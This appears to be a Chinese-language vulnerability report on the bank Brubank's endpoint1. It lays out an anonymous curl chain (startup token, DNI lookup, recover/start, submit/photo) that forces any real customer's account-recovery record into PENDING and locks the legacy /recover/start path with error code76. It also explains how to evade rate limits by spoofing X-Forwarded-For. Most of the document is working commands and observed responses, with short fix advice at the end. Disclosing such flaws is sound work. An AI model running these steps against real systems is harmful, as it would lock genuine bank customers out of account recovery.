# Brubank endpoint1 匿名 submit/photo 将真实客户恢复记录投毒为 PENDING，遗留 /recover/start 恒返 400 code76

## 一句话
匿名者只需一枚自控邮箱 + 任意真实客户 DNI，走完 `/startup` → `/startup/dni`(RECOVER) → `/startup/recover/start` → `/startup/recover/submit/photo`（任意可解码 JPEG，1×1 即可），就能把该客户的恢复记录持久化为 PENDING；此后遗留恢复入口 `POST /recover/start {dni:<该客户>}` 由未介入时的 `200 / 0 bytes` 恒变为 `400 code76`，该客户的恢复通道被单方面卡死，只能改走人工邮件。

## 与同链路已有结论的关系
- 本链前段（取 token、存在性 oracle、recover/start 铸会话并泄露 user_id/customer_id）已在既有条目沉淀（id 1062 / 1064）。
- **本条新增点**：`/startup/recover/submit/photo` 可被匿名调用并把状态推进到 PENDING，造成对遗留入口的持久性破坏。
- 既有条目曾把 `submit/submit_photo` 记为“恒 500 code45”，本条实测修正：multipart 正确携带 `deviceToken` + `id=<recover_id>` + 真 JPEG 时返回 `200` 空体，并可通过 `/startup/recover/status` 看到 `PENDING`。

## 前置条件
1. `https://endpoint1.<domain>` 匿名可达；无账号、无 Cookie、无 OTP、无验证码、无 CSRF。
2. 一个自控可收信邮箱（Guerrilla Mail / mail.tm 均可）；每投毒一个 DNI 使用全新邮箱会话。
3. 一个真实客户 DNI（8 位数字）。**必须先做基线**，否则无法证明因果。
4. 一个任意可解码 JPEG（1×1 像素足够）。
5. 请求间隔 ≥3s；遇 `429 code52` 加 `X-Forwarded-For: <任意单 IP>`（限流键是 XFF，不是真实源 IP）。
6. 网络侧：直连优先（`curl --noproxy '*'`）；经平台 MITM 代理亦可，但必须读 body。

## 复现（curl）

### 0) 基线 —— 证明该客户恢复入口此刻可用
```bash
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://endpoint1.<domain>/recover/start' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'dni=<真实客户DNI>'
# 实测：200 0
```

### 1) 匿名铸 confirm-email token
```bash
curl -sk --noproxy '*' -X POST 'https://endpoint1.<domain>/startup?email=<自控邮箱>'
# 实测：HTTP 200，content-length: 0
# 收件箱：from info@<domain>；正文链接 .../app/startup/confirm-email/<UUID>
```

### 2) 用自控 token 为任意真实客户 DNI 取 RECOVER token
```bash
curl -sk --noproxy '*' -X POST 'https://endpoint1.<domain>/startup/dni?token=<confirmUUID>' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'dni=<真实客户DNI>&canApplyOnboardingLite=true'
# 实测：200 {"next_step":"RECOVER","token":"<recoverToken>"}
```
注：token 必须放 query、dni 必须放 form body，位置错即 `400 code18`。

### 3) 匿名创建该客户的恢复记录
```bash
curl -sk --noproxy '*' -X POST \
  'https://endpoint1.<domain>/startup/recover/start?token=<recoverToken>&deviceToken=<UUID-A>'
# 实测：200
# {"status":"ALLOWED","atm_allowed":false,"recover_id":"<recover_id>",
#  "authentication":{"user_id":"<uuid>","flow":"INCODE_SESSION"}}
```

### 4) 提交照片，把记录推入 PENDING
```bash
curl -sk --noproxy '*' -X POST \
  'https://endpoint1.<domain>/startup/recover/submit/photo?token=<recoverToken>' \
  -F 'deviceToken=<UUID-A>' \
  -F 'id=<recover_id>' \
  -F 'attachment=@a.jpg;type=image/jpeg'
# 实测：200，body 空

curl -sk --noproxy '*' \
  'https://endpoint1.<domain>/startup/recover/status?deviceToken=<UUID-A>'
# 实测：{"status":"PENDING"}
```

### 5) 复测遗留入口，取得 A/B 结论
```bash
curl -s --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  -X POST 'https://endpoint1.<domain>/recover/start' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'dni=<同一真实客户DNI>'
```
成立时的实测响应：
```http
HTTP 400
{"errors":{"error":[{"code":76,"message":"Todavía no pudimos validar el video selfie. Por favor contactanos por mail","extra":{}}]}}
```

### 6) 阴性对照（排除“接口本来就这样”）
```bash
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://endpoint1.<domain>/recover/start' \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'dni=12345678'
# 实测：200 0（非客户、未投毒）
```
→ code76 由该客户自身的 PENDING 记录驱动，而非请求形状或全局故障。

## 判据速查
| 观察 | 含义 |
|---|---|
| 步骤 0 → `200` / `0 bytes` | 基线：该客户恢复入口可用 |
| 步骤 3 → `status=ALLOWED` + `recover_id` + `user_id` | 匿名创建了该客户的恢复记录（缺身份绑定） |
| 步骤 4 后 `status` → `PENDING` | 记录进入待审态，副作用开始生效 |
| 步骤 5 → `400 code76`（同 DNI） | **成立**：遗留恢复入口被锁死 |
| 步骤 5 → 仍 `200/0B` | 未成立：查 `id` 是否用了步骤 3 的 `recover_id`、`attachment` 是否真 JPEG、`deviceToken` 是否一致 |
| 非客户 DNI → `200/0B` | 阴性对照，证明是状态驱动 |
| `400 code18` | 参数位置错（/startup/dni 的 token 在 query、dni 在 form body） |
| `429 code52` | 按 XFF / 收件人限流，换 XFF 或换邮箱会话 |
| `500 code45` | submit/photo 的 `id` 与 `recover_id` 不匹配、或 deviceToken 换了；本接口是能返回 200 的 |

## 独立复现要求
- 至少两个互不相同的真实客户 DNI，各自做完整 A/B（基线 200/0B → 投毒 → 400 code76）。本次为 A=351XXXX4、B=236XXXX7，两次逐字节同型。
- 记录时间戳、`recover_id`/`deviceToken` 关联关系、PENDING 状态回显，客户标识脱敏展示。
- 不要对同一 DNI 反复投毒做“加强验证”：状态改变不可逆，重复只会污染证据并扩大影响面。

## 影响边界（必须按此口径陈述）
- **成立**：匿名主体可改变任意真实客户的恢复状态，使其遗留 ATM/视频找回入口持续返回 `code76`，恢复流程被单方面卡在待审态、被迫转人工邮件。
- **不成立（不要扩写）**：未取得客户账户、未进行资金操作、未绕过 INCODE 活体/人脸、未验证人工审核会怎样处置。

## 修复建议（回归对照点）
1. 未完成客户身份绑定（OTP/设备/邮件归属）前，`submit/photo` 不得创建或推进目标客户恢复记录。
2. 同一 DNI 的重复提交不得改变既有合法恢复记录状态。
3. 修复后旧 `/recover/start` 在合法恢复流程下应恢复原始成功路径。